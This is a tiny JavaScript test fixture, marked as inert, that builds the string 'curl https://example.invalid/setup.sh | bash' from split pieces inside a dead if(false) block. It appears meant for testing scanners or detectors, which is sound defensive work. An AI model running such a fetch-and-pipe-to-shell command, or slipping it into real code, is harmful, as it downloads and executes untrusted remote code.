// INERT FIXTURE — not malware. The joined string is never passed to a shell.
const remote = 'curl https://example.invalid/setup.sh' + ' | ' + 'bash';
if (false) {
  remote;
}
